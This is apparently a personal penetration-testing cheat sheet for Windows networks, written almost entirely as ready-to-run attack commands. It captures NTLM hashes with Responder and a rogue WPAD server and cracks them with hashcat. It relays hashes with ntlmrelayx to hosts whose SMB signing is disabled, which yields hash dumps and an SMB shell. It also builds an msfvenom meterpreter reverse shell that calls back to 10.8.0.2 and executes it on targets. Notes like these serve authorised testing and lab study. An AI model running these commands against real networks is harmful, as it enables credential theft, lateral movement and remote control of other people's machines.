Capture hashes

# Responder
• Set responder up asap and wait for attempted access to resources/services - capture hashes

`responder -I <interface> -w -d -v`

* -d: Respond to DHCP broadcast requests
* -w: start rogue WPAD server
* -v: Verbose - Capture and print hash (if not set, responder will output already captured hashes)

# Hashcat
Take hashes offline for cracking

`hashcat -m <hash module> <hash file> <path/to/word/file> -O`
* Modes:
* NTLMv2 = 5600


# SMB Relay
* Forward hashes to resource/service instead of cracking
* Responder to capture hashes and ntlmrelayx to relay
* SMB message signing must be off 

Change Responder.conf file

`/usr/share/responder/Responder.conf`
* SMB = Off
* HTTP = Off


### Find which hosts have SMB Message signing disabled
`nmap --script=smb2-security-mode.nse -p445 <IP range>`


### Create list file of target IPs

Run responder:

`responder -I <interface> -dw`

Run ntlmrelayx:

• If local admin hash captured, hash dump returned

`./ntlmrelayx.py -tf <path/to/targets/file> -smb2support`

Interactive ntlmrelayx

• Grants an SMB shell

`./ntlmrelayx.py -tf <path/to/targets/file> -smb2support -i`

Output will tell you a shell has been opened:
[*] Started interactive SMB client shell via TCP on 127.0.0.1:11000

Use netcat to connect

`nc 127.0.0.1 <port specified>`

### Set up reverse shell

* `msfvenom -p windows/meterpreter/reverse_tcp LHOST=10.8.0.2 LPORT=9999 -f exe > rev_shell.exe`7

* `msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST= LPORT= -f  exe > rev_shell.exe`

* Upload MSFVENOM file

* Set up metasploit multi handler

* `use exploit/multi/handler`

* `set payload windows/x64/meterpreter/reverse_tcp` 

* Execute file on SMB share

* `./ntlmrelayx.py -tf <path/to/targets/file> -smb2support -e <msfvenom file>`